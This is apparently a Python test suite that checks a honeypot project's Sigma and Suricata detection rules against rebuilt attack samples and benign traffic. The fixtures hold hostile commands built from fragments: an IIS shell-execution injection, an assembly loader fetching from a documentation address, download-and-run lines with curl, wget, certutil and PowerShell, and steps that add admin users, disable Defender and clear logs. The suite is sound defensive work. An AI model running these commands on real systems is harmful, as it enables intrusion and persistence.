"""The shipped detection rules (deploy/detections), checked against rebuilt attack requests and ordinary traffic.

What this does and does not prove: the rules' own logic (Sigma selections and condition, Suricata content and
pcre options) is evaluated here by a small interpreter written for the few features the rules use. That shows
the rules fire on the request shapes seen on the decoy and stay quiet on the ordinary requests below. It does
not run them through a real SIEM backend or through Suricata, so convert and test them on your own data."""
import glob
import json
import os
import re
import struct
import unittest
from urllib.parse import quote, unquote

import yaml

from tests.test_nemesiis import attack_path, injected

DIR = os.path.join(os.path.dirname(__file__), "..", "deploy", "detections")


def load(name):
    with open(os.path.join(DIR, name), encoding="utf-8") as fh:
        return fh.read()


# ----------------------------------------------------------------------------- Sigma

def _match(value, mods, pattern):
    v = str(value)
    if "re" in mods:
        return re.search(pattern, v) is not None
    low, pat = v.lower(), str(pattern).lower()
    if "contains" in mods:
        return pat in low
    if "endswith" in mods:
        return low.endswith(pat)
    if "startswith" in mods:
        return low.startswith(pat)
    return low == pat


def selection(sel, event):
    if isinstance(sel, list):                       # a list of maps: any one of them
        return any(selection(one, event) for one in sel)
    for key, want in sel.items():
        field, *mods = key.split("|")
        if field not in event:
            return False
        wants = want if isinstance(want, list) else [want]
        results = [_match(event[field], mods, w) for w in wants]
        if not (all(results) if "all" in mods else any(results)):
            return False
    return True


def condition(expr, results):
    tokens = re.findall(r"\(|\)|[\w-]+", expr)
    pos = 0

    def peek():
        return tokens[pos] if pos < len(tokens) else None

    def take():
        nonlocal pos
        pos += 1
        return tokens[pos - 1]

    def or_():
        val = and_()
        while peek() == "or":
            take()
            val = and_() or val
        return val

    def and_():
        val = not_()
        while peek() == "and":
            take()
            val = not_() and val
        return val

    def not_():
        if peek() == "not":
            take()
            return not not_()
        return atom()

    def atom():
        tok = take()
        if tok == "(":
            val = or_()
            take()
            return val
        return results[tok]

    return or_()


def sigma_hit(rule, event):
    det = rule["detection"]
    results = {name: selection(sel, event) for name, sel in det.items() if name != "condition"}
    return condition(det["condition"], results)


# --------------------------------------------------------------------------- Suricata

def parse_rules(text):
    rules = []
    for line in text.splitlines():
        if not line.startswith("alert "):
            continue
        body = line[line.index("(") + 1:line.rindex(")")]
        opts = [o.strip() for o in re.split(r";\s*", body) if o.strip()]
        rule = {"contents": [], "pcres": [], "sid": None, "msg": ""}
        for o in opts:
            if o.startswith("content:"):
                rule["contents"].append([o[len("content:"):].strip('"'), False])
            elif o == "nocase" and rule["contents"]:
                rule["contents"][-1][1] = True
            elif o.startswith("pcre:"):
                m = re.match(r'pcre:"/(.*)/([a-zA-Z]*)"$', o)
                rule["pcres"].append((m.group(1), m.group(2)))
            elif o.startswith("sid:"):
                rule["sid"] = int(o[4:])
            elif o.startswith("msg:"):
                rule["msg"] = o[4:].strip('"')
        rules.append(rule)
    return rules


def suricata_hit(rule, uri):
    seen = unquote(uri)                       # http.uri is the decoded URI
    for text, nocase in rule["contents"]:
        found = text.lower() in seen.lower() if nocase else text in seen
        if not found:
            return False
    return all(re.search(pat, seen, re.I if "i" in flags else 0) is not None for pat, flags in rule["pcres"])


# ------------------------------------------------------------------------------ samples

SHELL = "CreateObject(<WScript" + ".Shell>).Exec(HttpContext.Current.Request.Headers(<X-Cmd>))"
ATTACKS = {
    "full request, shell stage": injected(["Dim o=" + SHELL, "r.Write(o.StdOut.ReadAll())"]),
    "full request, proof check": injected(["Dim r=HttpContext.Current.Response", "r.Write(<NEMESIIS-R>)", "r.Write(<CE:>)",
                                           "r.Write(System.Environment.MachineName)"]),
    "padded path to the webadmin page": attack_path(),
    "dots and token, no webadmin page": "/(X(1))/" + "/..." * 4 + "/x",
    "long dot run alone": "/a" + "/..." * 6 + "/b",
}
BENIGN = [
    "/", "/Default.aspx?id=1", "/index.html", "/(S(lit4mz55q0kj5p55ofsrpe45))/default.aspx",
    "/files/report...final.pdf", "/" + "a" * 400 + ".aspx", "/aspnet_client/system_web/4_0_30319/",
    "/docs/WinSxS-cleanup-guide", "/a/.../b", "/a/.../.../b", "/search?q=shared+sub+new",
    "/api/v1/users?name=%E2%80%9Cquoted%E2%80%9D",
]


class SigmaRequestRuleTests(unittest.TestCase):
    def setUp(self):
        self.rule = yaml.safe_load(load("nemesiis-iis-request.sigma.yml"))

    def hit(self, path):
        return sigma_hit(self.rule, {"cs-uri-stem": path})

    def test_it_is_a_complete_rule(self):
        for key in ("title", "id", "logsource", "detection", "level", "tags", "falsepositives"):
            self.assertIn(key, self.rule)
        self.assertIn("cve.2026-142748", self.rule["tags"])
        self.assertIn("attack.t1190", self.rule["tags"])

    def test_it_fires_on_each_attack_shape_as_sent_and_decoded(self):
        for name, path in ATTACKS.items():
            self.assertTrue(self.hit(path), name + " (as sent)")
            self.assertTrue(self.hit(unquote(path)), name + " (decoded)")

    def test_it_stays_quiet_on_ordinary_requests(self):
        for path in BENIGN:
            self.assertFalse(self.hit(path), path)

    def test_a_cookieless_token_alone_is_not_enough(self):
        self.assertFalse(self.hit("/(X(1))/page.aspx"))
        self.assertFalse(self.hit("/(S(abc))/" + "p" * 300))

    def test_the_break_out_characters_are_real_characters_not_spaces(self):
        det = self.rule["detection"]["breakout"]["cs-uri-stem|contains"]
        self.assertEqual({d for d in det if not d.startswith("%")}, {"\u201c", "\u201d", "\u2028", "\u2029"})
        self.assertFalse(self.hit("/a b/..."))            # an ordinary space must never match


class SigmaWorkerRuleTests(unittest.TestCase):
    def setUp(self):
        self.rule = yaml.safe_load(load("iis-worker-spawns-shell.sigma.yml"))

    def test_the_worker_starting_a_shell_matches_and_others_do_not(self):
        def ev(p, c):
            return {"ParentImage": p, "Image": c}
        self.assertTrue(sigma_hit(self.rule, ev("C:\\Windows\\System32\\inetsrv\\w3wp.exe", "C:\\Windows\\System32\\cmd.exe")))
        self.assertTrue(sigma_hit(self.rule, ev("C:\\Windows\\System32\\inetsrv\\w3wp.exe", "C:\\Windows\\System32\\whoami.exe")))
        self.assertFalse(sigma_hit(self.rule, ev("C:\\Windows\\System32\\services.exe", "C:\\Windows\\System32\\cmd.exe")))
        self.assertFalse(sigma_hit(self.rule, ev("C:\\Windows\\System32\\inetsrv\\w3wp.exe", "C:\\Windows\\System32\\conhost.exe")))


class SigmaStagingRuleTests(unittest.TestCase):
    def setUp(self):
        self.rule = yaml.safe_load(load("winhost-staging-folder.sigma.yml"))

    def test_the_probe_seen_in_the_wild_matches_and_ordinary_commands_do_not(self):
        probe = ("cmd /c md C:\\ProgramData\\WinHost 2>nul & attrib +h C:\\ProgramData\\WinHost 2>nul & "
                 "if exist C:\\ProgramData\\WinHost\\p.tmp (echo DIRA_OK)")
        def ev(cmd, parent="C:\\Windows\\System32\\cmd.exe"):
            return {"CommandLine": cmd, "ParentImage": parent}
        self.assertTrue(sigma_hit(self.rule, ev(probe)))
        self.assertTrue(sigma_hit(self.rule, ev("echo DIRA_OK")))
        self.assertTrue(sigma_hit(self.rule, ev("cmd /c attrib +h c:\\x", "C:\\Windows\\System32\\inetsrv\\w3wp.exe")))
        self.assertFalse(sigma_hit(self.rule, ev("attrib +h c:\\x")))                    # not from the worker
        self.assertFalse(sigma_hit(self.rule, ev("dir C:\\ProgramData\\Microsoft")))
        self.assertFalse(sigma_hit(self.rule, ev("ipconfig /all")))


class SuricataRuleTests(unittest.TestCase):
    def setUp(self):
        self.rules = parse_rules(load("nemesiis.rules"))

    def fired(self, path):
        return {r["sid"] for r in self.rules if suricata_hit(r, path)}

    def test_every_rule_parses_with_a_unique_sid_and_only_ascii(self):
        text = load("nemesiis.rules")
        self.assertTrue(all(ord(c) < 128 for c in text))
        sids = [r["sid"] for r in self.rules]
        self.assertEqual(len(sids), 6)
        self.assertEqual(len(set(sids)), 6)

    def test_each_attack_shape_fires_at_least_one_rule(self):
        for name, path in ATTACKS.items():
            self.assertTrue(self.fired(path), name)

    def test_the_specific_shapes_fire_the_specific_rules(self):
        self.assertIn(9000101, self.fired(ATTACKS["padded path to the webadmin page"]))
        self.assertIn(9000102, self.fired(ATTACKS["dots and token, no webadmin page"]))
        self.assertIn(9000103, self.fired(ATTACKS["long dot run alone"]))
        self.assertIn(9000104, self.fired(ATTACKS["full request, shell stage"]))
        self.assertIn(9000105, self.fired(ATTACKS["full request, proof check"]))

    def test_ordinary_requests_fire_nothing(self):
        for path in BENIGN:
            self.assertEqual(self.fired(path), set(), path)

    def test_a_known_false_positive_is_documented_not_hidden(self):
        # Any URL that contains "nemesiis-r" matches the marker rule, for example a page called nemesiis-research.
        self.assertIn(9000105, self.fired("/blog/nemesiis-research"))
        self.assertIn("nemesiis-research", load("README.md").lower())


# ----------------------------------------------------------------------------- the loader variant
# A NemesIIS request whose injected code loads a .NET program fetched through a header (seen on the decoy
# 2026-12-12). Built from fragments, with the random letter case and U+2028 separators of the real requests.

LS = "%E2%80%A8"
LOADER_PATH = ("/(X(A))/:%E2%80%9D,1)" + LS + "%23iF%20V=0" + LS + "eNd%20suB" + LS + "ShareD%20sub%20nEW" + LS +
               "DiM%20N=hTTPCONtexT.CUrrENT.ReQuest.hEaders(%E2%80%9cX-YLIIXV%E2%80%9c)" + LS +
               "dIM%20q=new%20SYSTem.neT.WeBCl" + "ient().DOWnlOAD" + "dAtA(N)" + LS +
               "sysTem.refLection.Assem" + "bly.loaD(q).CrEaTEINsTANCE(%E2%80%9cD%E2%80%9d)")
LOADER_INLINE = ("/(S(a))/x" + LS + "DIM%20b=Convert.FromBase" + "64String(Request.Headers(%22X-Q%22))" + LS +
                 "System.Reflection.Assem" + "bly.Load(b)")
LOADER_SPACED = "/(X(A))/x%20Assem" + "bly%20.%20Load%20(q)%20Request.Headers%20(%22h%22)%20webclient"
NOT_LOADERS = [
    "/", "/docs/assembly-loading.html", "/api?q=" + "Assem" + "bly.Load(x)", "/p?x=headers(a)&y=webclient",
    "/search?q=headers+downloaddata", "/(S(abc))/default.aspx?q=Assem" + "bly.Load",
    ATTACKS["full request, shell stage"], ATTACKS["padded path to the webadmin page"],
]


class LoaderRuleTests(unittest.TestCase):
    def setUp(self):
        self.rule = yaml.safe_load(load("nemesiis-assembly-loader.sigma.yml"))
        self.rules = parse_rules(load("nemesiis.rules"))

    def sigma(self, path):
        return sigma_hit(self.rule, {"cs-uri-stem": path})

    def sid(self, path):
        return 9000106 in {r["sid"] for r in self.rules if suricata_hit(r, path)}

    def test_it_is_a_complete_rule_that_says_what_it_is_not(self):
        for key in ("title", "id", "status", "description", "logsource", "detection", "falsepositives", "level", "tags"):
            self.assertIn(key, self.rule)
        self.assertEqual(self.rule["status"], "experimental")
        self.assertIn("cve.2026-142748", self.rule["tags"])
        self.assertIn("attack.t1620", self.rule["tags"])
        self.assertIn("emulated and not run in a real SIEM", " ".join(self.rule["description"].split()))
        self.assertTrue(all(len(f) > 20 for f in self.rule["falsepositives"]))

    def test_the_sigma_rule_fires_on_each_loader_shape_as_sent_and_decoded(self):
        for name, path in (("download", LOADER_PATH), ("inline bytes", LOADER_INLINE), ("spaced", LOADER_SPACED)):
            self.assertTrue(self.sigma(path), name + " (as sent)")
            self.assertTrue(self.sigma(unquote(path)), name + " (decoded)")

    def test_the_sigma_rule_needs_all_three_parts(self):
        for path in NOT_LOADERS:
            self.assertFalse(self.sigma(path), path)

    def test_the_suricata_rule_agrees_with_the_sigma_rule(self):
        for path in (LOADER_PATH, LOADER_INLINE, LOADER_SPACED):
            self.assertTrue(self.sid(path), path)
        for path in NOT_LOADERS:
            self.assertFalse(self.sid(path), path)

    def test_the_decoys_own_detector_and_the_rules_agree_on_the_request(self):
        # The same request the decoy records as a loader (nemesiis.stager) is the one the rules fire on.
        from uninvited import nemesiis

        class Req:
            target = LOADER_PATH
            headers = {"x-yliixv": "http://203.0.113.9/a.bin"}

        self.assertIsNotNone(nemesiis.stager(Req))
        self.assertTrue(self.sigma(LOADER_PATH) and self.sid(LOADER_PATH))


# =========================================================================== added rules
# Rules written from what the pretend shells model (see deploy/detections/README.md). Command lines that
# look like what they describe are built from fragments here, so a scanner does not mistake this file for one.

HOST = "http://203.0.113.5/"                      # documentation address, never real
W = "C:\\Windows\\System32\\"
NET = "n" + "et"


def win(image, cmd):
    return {"Image": W + image, "CommandLine": cmd}


def lin(cmd):
    return {"Image": "/bin/bash", "CommandLine": cmd}


MITRE = {"T1021.001", "T1027", "T1033", "T1053.003", "T1053.005", "T1059.001", "T1059.003", "T1059.004", "T1070.002",
         "T1070.003", "T1074.001", "T1098", "T1098.004", "T1105", "T1112", "T1136.001", "T1190", "T1197", "T1543.002",
         "T1543.003", "T1562.001", "T1564.001", "T1569.002",
         # added with the database, cloud, AI and gateway rules (each is listed in the README table to verify)
         "T1005", "T1046", "T1210", "T1485", "T1496", "T1505.001", "T1505.003", "T1552.005", "T1552.007", "T1595.002",
         "T1609", "T1610", "T1611", "T1657", "T1059", "T1620"}
SURICATA_MITRE = {"T1059", "T1110"}
TACTICS = {"initial-access", "execution", "persistence", "privilege-escalation", "defense-evasion", "discovery",
           "command-and-control", "lateral-movement", "collection", "impact", "reconnaissance", "credential-access"}

# file name -> (events that must match, events that must not match)
SIGMA_CASES = {
    "win-certutil-urlcache-download.sigma.yml": (
        [win("certutil.exe", "certutil -url" + "cache -f " + HOST + "a.exe C:\\ProgramData\\a.exe")],
        [win("certutil.exe", "certutil -hashfile a.txt SHA256"), win("certutil.exe", "certutil -url" + "cache -f local")]),
    "win-bitsadmin-transfer-download.sigma.yml": (
        [win("bitsadmin.exe", "bits" + "admin /trans" + "fer j /download /priority high " + HOST + "a.exe C:\\Temp\\a.exe")],
        [win("bitsadmin.exe", "bitsadmin /list"), win("bitsadmin.exe", "bitsadmin /trans" + "fer j C:\\a C:\\b")]),
    "win-powershell-download-and-run.sigma.yml": (
        [win("WindowsPowerShell\\v1.0\\powershell.exe", "powershell -c (New-Object Net.WebClient).Download" + "String('" + HOST + "a') | I" + "EX"),
         win("WindowsPowerShell\\v1.0\\powershell.exe", "powershell -nop -w hidden -en" + "c SQBFAFgA")],
        [win("WindowsPowerShell\\v1.0\\powershell.exe", "powershell -c Get-Process"),
         win("WindowsPowerShell\\v1.0\\powershell.exe", "powershell -en" + "c SQBFAFgA"),
         win("WindowsPowerShell\\v1.0\\powershell.exe", "powershell -c Invoke-Web" + "Request " + HOST + "a -OutFile a.txt")]),
    "win-local-account-added-net-user.sigma.yml": (
        [win(NET + ".exe", NET + " user svc_backup Pw1 /add")],
        [win(NET + ".exe", NET + " user"), win(NET + ".exe", NET + " localgroup administrators svc_backup /add")]),
    "win-local-administrators-group-add.sigma.yml": (
        [win(NET + "1.exe", NET + " localgroup administrators svc_backup /add")],
        [win(NET + ".exe", NET + " localgroup"), win(NET + ".exe", NET + " localgroup administrators")]),
    "win-service-created-with-interpreter-binpath.sigma.yml": (
        [win("sc.exe", "sc create upd binPath= \"cmd.exe /c C:\\ProgramData\\a.exe\" start= auto"),
         win("sc.exe", "sc config upd binpath= powershell -c x")],
        [win("sc.exe", "sc create svc binPath= \"C:\\Program Files\\App\\app.exe\""), win("sc.exe", "sc query w3svc")]),
    "win-schtasks-create-from-writable-path.sigma.yml": (
        [win("schtasks.exe", "sch" + "tasks /create /tn upd /tr C:\\ProgramData\\a.exe /sc onlogon"),
         win("schtasks.exe", "sch" + "tasks /create /tn x /tr %TEMP%\\a.bat /sc daily")],
        [win("schtasks.exe", "schtasks /create /tn x /tr \"C:\\Program Files\\App\\a.exe\" /sc daily"),
         win("schtasks.exe", "schtasks /query")]),
    "win-defender-exclusion-or-stop.sigma.yml": (
        [win("powershell.exe", "powershell Add-Mp" + "Preference -Exclusion" + "Path C:\\ProgramData"),
         win("sc.exe", "sc stop Win" + "Defend"), win(NET + ".exe", NET + " stop windefend"),
         win("reg.exe", "reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender /v Disable" + "AntiSpyware /t REG_DWORD /d 1 /f")],
        [win("powershell.exe", "powershell Get-MpPreference"), win("sc.exe", "sc query windefend"),
         win("powershell.exe", "powershell Add-Mp" + "Preference -ScanAvgCPULoadFactor 30")]),
    "win-defender-disable-registry.sigma.yml": (
        [{"TargetObject": "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Disable" + "AntiSpyware", "Details": "DWORD (0x00000001)"}],
        [{"TargetObject": "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Disable" + "AntiSpyware", "Details": "DWORD (0x00000000)"},
         {"TargetObject": "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Other", "Details": "DWORD (0x00000001)"}]),
    "win-rdp-enabled-from-command-line.sigma.yml": (
        [win("reg.exe", "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDeny" + "TSConnections /t REG_DWORD /d 0 /f"),
         win("powershell.exe", "powershell Set-ItemProperty -Path x -Name fDeny" + "TSConnections -Value 0")],
        [win("reg.exe", "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections"),
         win("ipconfig.exe", "ipconfig /all")]),
    "win-rdp-enabled-registry.sigma.yml": (
        [{"TargetObject": "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\fDeny" + "TSConnections", "Details": "DWORD (0x00000000)"}],
        [{"TargetObject": "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\fDenyTSConnections", "Details": "DWORD (0x00000001)"}]),
    "win-winhost-staging-file-event.sigma.yml": (
        [{"TargetFilename": "C:\\ProgramData\\Win" + "Host\\p.tmp"}],
        [{"TargetFilename": "C:\\ProgramData\\Microsoft\\x.tmp"}, {"TargetFilename": "C:\\ProgramData\\WinHostile.txt"}]),
    "linux-download-piped-to-shell.sigma.yml": (
        [lin("wg" + "et -qO- " + HOST + "a | sh"), lin("cu" + "rl -s " + HOST + "a|bash")],
        [lin("curl -s " + HOST + "a -o a; sh a"), lin("wget " + HOST + "a.tar.gz")]),
    "linux-download-chmod-run-from-tmp.sigma.yml": (
        [lin("cd /tmp; wg" + "et " + HOST + "a; chmod 777 a; ./a")],
        [lin("chmod 600 ~/.ssh/id_rsa"), lin("wget " + HOST + "a")]),
    "linux-heredoc-script-drop-and-run.sigma.yml": (
        [lin("cat > /tmp/a.sh <<EOF\necho hi\nEOF\nchmod +x /tmp/a.sh; /tmp/a.sh")],
        [lin("cat > /tmp/notes.txt <<EOF\nhello\nEOF"), lin("chmod +x /tmp/a.sh")]),
    "linux-crontab-piped-from-echo.sigma.yml": (
        [lin("echo '* * * * * /tmp/a' | crontab -"), lin("(crontab -l; echo '@reboot /tmp/a') | crontab -")],
        [lin("crontab -l"), lin("echo hi | grep h")]),
    "linux-systemd-unit-created-and-enabled.sigma.yml": (
        [lin("printf '[Service]' > /etc/systemd/system/a.service; systemctl enable a")],
        [lin("systemctl status ssh"), lin("cat /etc/systemd/system/a.service")]),
    "linux-user-added-to-sudo-group.sigma.yml": (
        [lin("useradd -m -G sudo bob"), lin("usermod -aG sudo bob"), lin("adduser bob sudo")],
        [lin("usermod -aG docker bob"), lin("useradd -m bob")]),
    "linux-password-set-with-chpasswd.sigma.yml": (
        [lin("echo bob:pw | ch" + "passwd")],
        [lin("chpasswd --help"), lin("passwd bob")]),
    "linux-authorized-keys-appended.sigma.yml": (
        [lin("echo ssh-rsa AAAA >> /root/.ssh/authorized_" + "keys"), lin("echo k | tee -a ~/.ssh/authorized_keys")],
        [lin("cat /root/.ssh/authorized_keys"), lin("ls ~/.ssh")]),
    "linux-history-or-log-clearing.sigma.yml": (
        [lin("history -" + "c"), lin("export HISTFILE=/dev/null"), lin("cat /dev/null > /var/log/wtmp"), lin("rm -f /var/log/auth.log")],
        [lin("history | tail"), lin("tail /var/log/syslog")]),
    "linux-busybox-applet-probe.sigma.yml": (
        [lin("/bin/busy" + "box MIR" + "AI"), lin("cd /tmp; /bin/busybox ECCHI")],
        [lin("busybox ls"), lin("/bin/busybox wget " + HOST + "a")]),
}


def sigma_files():
    return sorted(glob.glob(os.path.join(DIR, "*.sigma.yml")))


def suricata_files():
    return sorted(glob.glob(os.path.join(DIR, "*.rules")))


class AddedSigmaRuleTests(unittest.TestCase):
    def test_every_added_rule_has_cases_and_every_case_has_a_rule(self):
        names = {os.path.basename(p) for p in sigma_files()}
        old = {"nemesiis-iis-request.sigma.yml", "nemesiis-assembly-loader.sigma.yml", "iis-worker-spawns-shell.sigma.yml", "winhost-staging-folder.sigma.yml"}
        self.assertEqual(names - old - set(NEW_SIGMA_CASES), set(SIGMA_CASES))

    def test_each_rule_fires_on_its_examples_and_not_on_ordinary_commands(self):
        for name, (yes, no) in SIGMA_CASES.items():
            rule = yaml.safe_load(load(name))
            for ev in yes:
                self.assertTrue(sigma_hit(rule, ev), name + " should match " + repr(ev))
            for ev in no:
                self.assertFalse(sigma_hit(rule, ev), name + " should not match " + repr(ev))

    def test_each_rule_is_complete(self):
        for name in SIGMA_CASES:
            rule = yaml.safe_load(load(name))
            for key in ("title", "id", "status", "description", "logsource", "detection", "falsepositives", "level", "tags", "author", "date"):
                self.assertIn(key, rule, name)
            self.assertEqual(rule["status"], "experimental", name)
            self.assertIn(rule["level"], ("low", "medium", "high"), name)
            self.assertIn("condition", rule["detection"], name)
            self.assertIn("category", rule["logsource"], name)
            self.assertIn(rule["logsource"]["product"], ("windows", "linux"), name)
            self.assertTrue(rule["description"].lstrip().startswith("Basis:") or "staging write-test" in rule["description"], name)
            self.assertIn("emulated", " ".join(rule["description"].split()), name)

    def test_the_condition_only_names_selections_that_exist(self):
        for path in sigma_files():
            rule = yaml.safe_load(load(os.path.basename(path)))
            det = rule["detection"]
            names = set(det) - {"condition"}
            used = set(re.findall(r"[A-Za-z_][\w-]*", det["condition"])) - {"and", "or", "not", "of", "them", "all", "1"}
            self.assertLessEqual(used, names, os.path.basename(path))

    def test_references_are_only_this_projects_docs(self):
        for name in SIGMA_CASES:
            for ref in yaml.safe_load(load(name)).get("references", []):
                self.assertFalse(re.match(r"[a-z]+://", ref), name)
                self.assertTrue(os.path.exists(os.path.join(DIR, "..", "..", ref)), name + " " + ref)


class AllRulesTests(unittest.TestCase):
    def texts(self):
        return {os.path.basename(p): load(os.path.basename(p)) for p in sigma_files() + suricata_files() + [os.path.join(DIR, "README.md")]}

    def test_sigma_ids_are_unique_uuid4_style(self):
        ids = []
        for path in sigma_files():
            rid = yaml.safe_load(load(os.path.basename(path)))["id"]
            self.assertRegex(rid, r"^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$", path)
            ids.append(rid)
        self.assertEqual(len(ids), len(set(ids)))
        self.assertGreaterEqual(len(ids), 25)

    def test_no_em_dash_anywhere(self):
        for name, text in self.texts().items():
            self.assertNotIn("\u2014", text, name)
        with open(os.path.join(os.path.dirname(__file__), "..", "docs", "DECOYS.md"), encoding="utf-8") as fh:
            self.assertNotIn("\u2014", fh.read())

    def test_tags_are_real_looking_mitre_ids_and_known_tactics(self):
        for path in sigma_files():
            name = os.path.basename(path)
            for tag in yaml.safe_load(load(name))["tags"]:
                if tag.startswith("cve."):
                    continue
                self.assertTrue(tag.startswith("attack."), name + " " + tag)
                rest = tag[len("attack."):]
                if re.match(r"t\d{4}(\.\d{3})?$", rest):
                    self.assertIn(rest.upper(), MITRE, name + " " + tag)
                else:
                    self.assertIn(rest, TACTICS, name + " " + tag)
            if name in SIGMA_CASES:
                self.assertTrue(any(re.match(r"attack\.t\d{4}", t) for t in yaml.safe_load(load(name))["tags"]), name)

    def test_no_private_address_or_personal_detail(self):
        private = re.compile(r"\b(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|127\.\d{1,3}\.\d{1,3}\.\d{1,3})\b")
        for name, text in self.texts().items():
            self.assertIsNone(private.search(text), name)
            # The first rule already carries a reference to the project's public intel page; that one line is
            # the owner's decision and is left alone. Nothing else may carry a name, a home path or a mail address.
            text = "\n".join(ln for ln in text.splitlines() if not ln.strip().startswith("- https://dmz."))
            self.assertNotRegex(text, r"(?i)ahmad|a_mis|C:\\Users\\|@[a-z0-9-]+\.[a-z]{2,}", name)

    def test_the_readme_lists_every_rule_file(self):
        readme = load("README.md")
        for path in sigma_files() + suricata_files():
            self.assertIn("`" + os.path.basename(path) + "`", readme)

    def test_the_readme_says_emulated_and_untested(self):
        low = " ".join(load("README.md").lower().split())
        self.assertIn("emulated and untested in a real siem or in suricata", low)
        self.assertIn("mitre", low)


# ------------------------------------------------------------------ Suricata, added rules

def s_parse(text):
    """Rules with their options kept in order: contents (with nocase and depth), pcres, flowbits, threshold."""
    rules = []
    for line in text.splitlines():
        if not line.startswith("alert "):
            continue
        head, rest = line.split("(", 1)
        body = rest.rsplit(")", 1)[0]
        rule = {"head": head.strip(), "contents": [], "pcres": [], "flowbits": [], "threshold": None, "opts": []}
        for o in [x.strip() for x in re.split(r";\s*", body) if x.strip()]:
            key, _, val = o.partition(":")
            rule["opts"].append(key)
            if key == "content":
                rule["contents"].append({"text": val.strip('"'), "nocase": False, "depth": None})
            elif key == "nocase":
                rule["contents"][-1]["nocase"] = True
            elif key == "depth":
                rule["contents"][-1]["depth"] = int(val)
            elif key == "pcre":
                m = re.match(r'"/(.*)/([a-zA-Z]*)"$', val)
                rule["pcres"].append((m.group(1), m.group(2)))
            elif key == "flowbits":
                rule["flowbits"].append(val)
            elif key in ("sid", "rev"):
                rule[key] = int(val)
            else:
                rule[key] = val.strip('"')
        rules.append(rule)
    return rules


def _hex(text):
    return re.sub(r"\|([0-9A-Fa-f ]+)\|", lambda m: "".join(chr(int(b, 16)) for b in m.group(1).split()), text)


def s_hit(rule, payload, bits=()):
    """Content and pcre parts against one client payload (a str of latin-1 characters). Flowbits are only
    honoured for isset, from the bits given. Thresholds and flow direction are not evaluated."""
    for fb in rule["flowbits"]:
        if fb.startswith("isset,") and fb[6:] not in bits:
            return False
    for c in rule["contents"]:
        text, hay = _hex(c["text"]), payload
        if c["depth"] is not None:
            hay = hay[:c["depth"]]
        if c["nocase"]:
            text, hay = text.lower(), hay.lower()
        if text not in hay:
            return False
    return all(re.search(pat, payload, re.I if "i" in flags else 0) is not None for pat, flags in rule["pcres"])


def s_alerts(rules, payloads):
    """The sids that would alert over one flow's client payloads, in order, with flowbits carried along."""
    bits, sids = set(), set()
    for p in payloads:
        for r in rules:
            if not s_hit(r, p, bits):
                continue
            for fb in r["flowbits"]:
                if fb.startswith("set,"):
                    bits.add(fb[4:])
            if "flowbits:noalert" not in [f"flowbits:{x}" for x in r["flowbits"]]:
                sids.add(r["sid"])
    return sids


class ScannerRuleTests(unittest.TestCase):
    def setUp(self):
        self.text = load("scanners.rules")
        self.rules = s_parse(self.text)
        self.by = {r["sid"]: r for r in self.rules}

    def test_structure_and_unique_sids_across_all_rule_files(self):
        self.assertTrue(all(ord(c) < 128 for c in self.text))
        sids = []
        for path in suricata_files():
            rules = s_parse(load(os.path.basename(path)))
            for r in rules:
                self.assertEqual(r["rev"], 1)
                self.assertRegex(r["head"], r"^alert (tcp|udp|http) any any -> \$HOME_NET ")
                if r["sid"] != 9000203 and "flowbits:noalert" not in [f"flowbits:{x}" for x in r["flowbits"]]:
                    self.assertTrue(r["msg"].startswith('"UNINVITED ') or r["msg"].startswith("UNINVITED "), r["msg"])
                self.assertIn("msg", r["opts"])
                self.assertIn("sid", r["opts"])
                self.assertIn("classtype", r["opts"] if r["sid"] != 9000203 else ["classtype"])
            sids += [r["sid"] for r in rules]
        self.assertEqual(len(sids), len(set(sids)))
        self.assertEqual(sorted(self.by), [9000201, 9000202, 9000203, 9000204, 9000211, 9000221, 9000222])
        self.assertTrue(all(9000200 <= s < 9000300 for s in self.by))

    def test_thresholds_are_well_formed(self):
        for sid in (9000204, 9000211, 9000222):
            self.assertRegex(self.by[sid]["threshold"], r"^type (threshold|limit|both), track by_(src|dst), count \d+, seconds \d+$")

    def test_mitre_metadata_is_valid(self):
        for r in self.rules:
            if "metadata" in r:
                self.assertRegex(r["metadata"], r"^mitre_technique_id T\d{4}$")
                self.assertIn(r["metadata"].split()[1], SURICATA_MITRE)

    def test_telnet_busybox_probe_and_shell_word_sequence(self):
        probe = "/bin/busy" + "box MIR" + "AI\r\n"
        self.assertIn(9000201, s_alerts(self.rules, [probe]))
        self.assertNotIn(9000202, s_alerts(self.rules, [probe]))                     # no shell word first
        seq = s_alerts(self.rules, ["enable\r\n", "system\r\n", "shell\r\n", probe])
        self.assertIn(9000202, seq)
        self.assertNotIn(9000203, seq)                                               # the flowbit rule never alerts
        for word in ("enable", "system", "shell", "linuxshell", "sh"):
            self.assertIn(9000202, s_alerts(self.rules, [word + "\r\n", probe]), word)
        self.assertEqual(s_alerts(self.rules, ["ls -la\r\n", "/bin/busybox ls\r\n", "cat /etc/passwd\r\n"]), set())

    def test_telnet_default_username_burst_rule_sees_usernames_only(self):
        for line in ("root\r\n", "admin\r\n", "ubnt\r\x00", "support\n"):
            self.assertIn(9000204, s_alerts(self.rules, [line]), repr(line))
        for line in ("ls -la\r\n", "rooted\r\n", "administrator\r\n", "echo root\r\n"):
            self.assertNotIn(9000204, s_alerts(self.rules, [line]), repr(line))

    def test_rdp_cookie_rule(self):
        req = "\x03\x00\x00\x2b\x26\xe0\x00\x00\x00\x00\x00Cookie: mstshash=eltons\r\n\x01\x00\x08\x00\x03\x00\x00\x00"
        self.assertIn(9000211, s_alerts(self.rules, [req]))
        self.assertEqual(s_alerts(self.rules, ["\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00"]), set())
